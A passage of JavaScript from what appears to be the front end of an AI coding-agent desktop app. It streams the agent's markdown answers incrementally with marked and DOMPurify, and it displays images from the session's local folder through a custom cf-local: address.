// (paragraphs, lists, code), and a frame draws again only the blocks whose
// source changed: in practice, the last one. The markup is the same as
// setMarkdown makes of the same text. Two things could make the two differ, so
// an answer that has them is drawn whole: raw HTML, which can reach from one
// block into the next, and a link defined below the text that uses it.
// `live`: the answer is still being written. Once it is not, a block drawn
// from an older guess of its language (highlightCode) is drawn again.
function hasRawHtml(token) {
  let found = false;
  marked.walkTokens([token], (t) => { if (t.type === 'html') found = true; });
  return found;
}

// Reading the source into tokens is kept too (`before`: what this returned for
// the last frame): text added at the end changes only the last blocks, so only
// those are read again. Reading starts over at a block that follows a blank
// line and has another block after it: nothing added below can reach above it.
// A link definition can, so an answer that has one is read whole every time;
// so is one whose blocks marked does not give back exactly as they were written
// (`end`: a list in a quote, broken off), where a block's place is not known.
function streamTokens(before, source, options) {
  const text = source.replace(/\r\n|\r/g, '\n'); // as marked does, so that lengths agree
  if (before && !before.linked && before.end === before.text.length && text.startsWith(before.text)) {
    const { tokens } = before;
    let at = tokens.length;
    let offset = before.end;
    for (let blocks = 0; at > 0;) {
      at--;
      offset -= tokens[at].raw.length;
      if (tokens[at].type === 'space') continue;
      if (++blocks >= 2 && at > 0 && tokens[at - 1].type === 'space') break;
    }
    if (at > 0 && text.startsWith(tokens[at].raw, offset)) {
      const tail = marked.lexer(text.slice(offset), options);
      if (!Object.keys(tail.links).length) return readTokens(text, tokens.slice(0, at).concat(tail), false);
    }
  }
  const tokens = marked.lexer(text, options);
  return readTokens(text, tokens, Object.keys(tokens.links).length > 0, tokens.links);
}

const readTokens = (text, tokens, linked, links = {}) => ({
  text, tokens, linked, links, end: tokens.reduce((sum, token) => sum + token.raw.length, 0),
});

function streamMarkdown(node, text, live) {
  const source = text || '';
  const options = { ...marked.getDefaults(), gfm: true, breaks: false };
  const read = streamTokens(node.mdRead, source, options);
  // Only an answer still being written is read again.
  node.mdRead = live ? read : null;
  const { tokens } = read;
  const links = JSON.stringify(read.links);
  let blocks = node.mdBlocks && node.mdLinks === links ? node.mdBlocks : null;
  if (!blocks) {
    blocks = [];
    node.replaceChildren();
  }
  const last = tokens.length - 1;
  let from = 0;
  while (from < blocks.length && from < tokens.length && blocks[from].raw === tokens[from].raw
    && !(blocks[from].provisional && !(live && from === last))) from++;
  if (tokens.slice(from).some(hasRawHtml)) {
    setMarkdown(node, source);
    return;
  }
  for (const block of blocks.slice(from)) for (const child of block.nodes) child.remove();
  blocks = blocks.slice(0, from);
  const seen = new Set(blocks.flatMap((block) => block.shown));
  for (let i = from; i < tokens.length; i++) {
    const box = document.createElement('div');
    box.innerHTML = DOMPurify.sanitize(marked.parser([tokens[i]], options));
    // The block being written, and in it the code being written: the last one.
    const writing = live && i === last
      ? { key: `${i}:${box.querySelectorAll('pre').length}`, guess: node.mdGuess || null, provisional: false }
      : null;
    const shown = finishMarkdown(box, seen, writing);
    if (writing) node.mdGuess = writing.guess;
    const nodes = [...box.childNodes];
    blocks.push({ raw: tokens[i].raw, nodes, shown, provisional: Boolean(writing && writing.provisional) });
    node.append(...nodes);
  }
  node.mdBlocks = blocks;
  node.mdLinks = links;
  node.mdText = source;
  node.mdFinal = !blocks.some((block) => block.provisional);
}

// ── Images in the session's folder ─────────────────────────────────────────
// The agent writes ![a chart](out/plot.png) for an image it made on this
// computer. Nothing serves that path and the window has no filesystem, so the
// main process answers a cf-local: address for it (main/local-images.js). The
// window asks once what the file is (its time names the version) and keeps
// that: streamed text redraws its markdown every frame. The picture itself is
// the page's to keep and let go of, like any image it loads.
const localImages = new Map();        // `${sessionId}\n${path}` -> entry
const LOCAL_IMAGE_RECHECK_MS = 4000;  // a file written again is picked up this soon

function localImageUrl(sessionId, src, version, { full = false } = {}) {
  const query = new URLSearchParams({ session: sessionId, path: src, v: String(version || 0) });
  if (full) query.set('full', '1');
  return `cf-local://image/?${query}`;
}

function localImageEntry(sessionId, src) {
  const key = `${sessionId}\n${src}`;
  let entry = localImages.get(key);
  if (!entry) {
    entry = { key, sessionId, src, url: null, mtime: 0, error: null, at: 0, pending: null };
    localImages.set(key, entry);
  }
  if (!entry.pending && Date.now() - entry.at > LOCAL_IMAGE_RECHECK_MS) {
    entry.pending = call(cf.localImageInfo, { sessionId, path: src }).then((data) => {
      entry.mtime = data.mtime;
      entry.url = localImageUrl(sessionId, src, data.mtime);
      entry.error = null;
    }, (err) => {
      entry.url = null;
      entry.error = err.message || 'This image could not be read.';
    }).then(() => {
      entry.pending = null;
      entry.at = Date.now();
      for (const img of document.querySelectorAll('img[data-local]')) {
        if (img.dataset.local === key) paintLocalImage(img, entry);
      }
    });
  }
  return entry;
}

function paintLocalImage(img, entry) {
  if (entry.url) {
    img.classList.remove('broken');
    if (img.getAttribute('src') !== entry.url) {
      img.addEventListener('load', () => img.classList.add('ready'), { once: true });
      // There, but not something the main process could show (too large once
      // made smaller, or not an image after all).
      img.addEventListener('error', () => {
        if (img.getAttribute('src') !== entry.url) return;
        if (img.classList.contains('tool-image')) {
          img.remove();
          return;
        }
        img.classList.add('ready', 'broken');
        img.alt = `${entry.src} — This image could not be shown.`;
        img.title = img.alt;
      }, { once: true });
      img.src = entry.url;
    }
  } else if (entry.error) {
    // In a tool step the picture is an extra, not the message: drop it rather
    // than leave a broken box where the agent already reported what it saw.
    if (img.classList.contains('tool-image')) {
      img.remove();
      return;
    }
    img.removeAttribute('src');
    img.classList.add('ready', 'broken');
    img.alt = `${entry.src} — ${entry.error}`;
    img.title = img.alt;
  }
}

// Makes one <img> a picture of a local file, or leaves it alone when its src
// is a URL. Returns whether it took it over.
function adoptLocalImage(img, sessionId = S.current) {
  const raw = img.getAttribute('src') || img.getAttribute('data-local-src') || '';
  const src = window.CF_IMAGES ? CF_IMAGES.localImageSource(raw) : null;
  const folder = Boolean(sessionId && local(sessionId).cwd);
  if (!src) {
    // Half a path, because the answer is still being written. Keep it out of
    // sight instead of letting the window load it and draw a broken box.
    if (folder && raw && !/^[a-z][a-z0-9+.-]+:/i.test(raw)) {
      img.removeAttribute('src');
      img.hidden = true;
      return true;
    }
    return false;
  }
  if (!folder) return false;
  img.hidden = false;
  img.removeAttribute('src');
  img.dataset.local = `${sessionId}\n${src}`;
  img.dataset.localPath = src;
  img.alt = img.alt || src;
  img.title = src;
  paintLocalImage(img, localImageEntry(sessionId, src));
  return true;
}

// The same picture, larger, for the viewer: the version the conversation shows.
function fullLocalImage(img) {
  const [sessionId, src] = String(img.dataset.local || '').split('\n');
  const entry = localImages.get(img.dataset.local);
  return localImageUrl(sessionId, src, entry ? entry.mtime : Date.now(), { full: true });
}

function originOf(base) {
  try { return new URL(base).origin; } catch { return 'https://codingfleet.com'; }
}
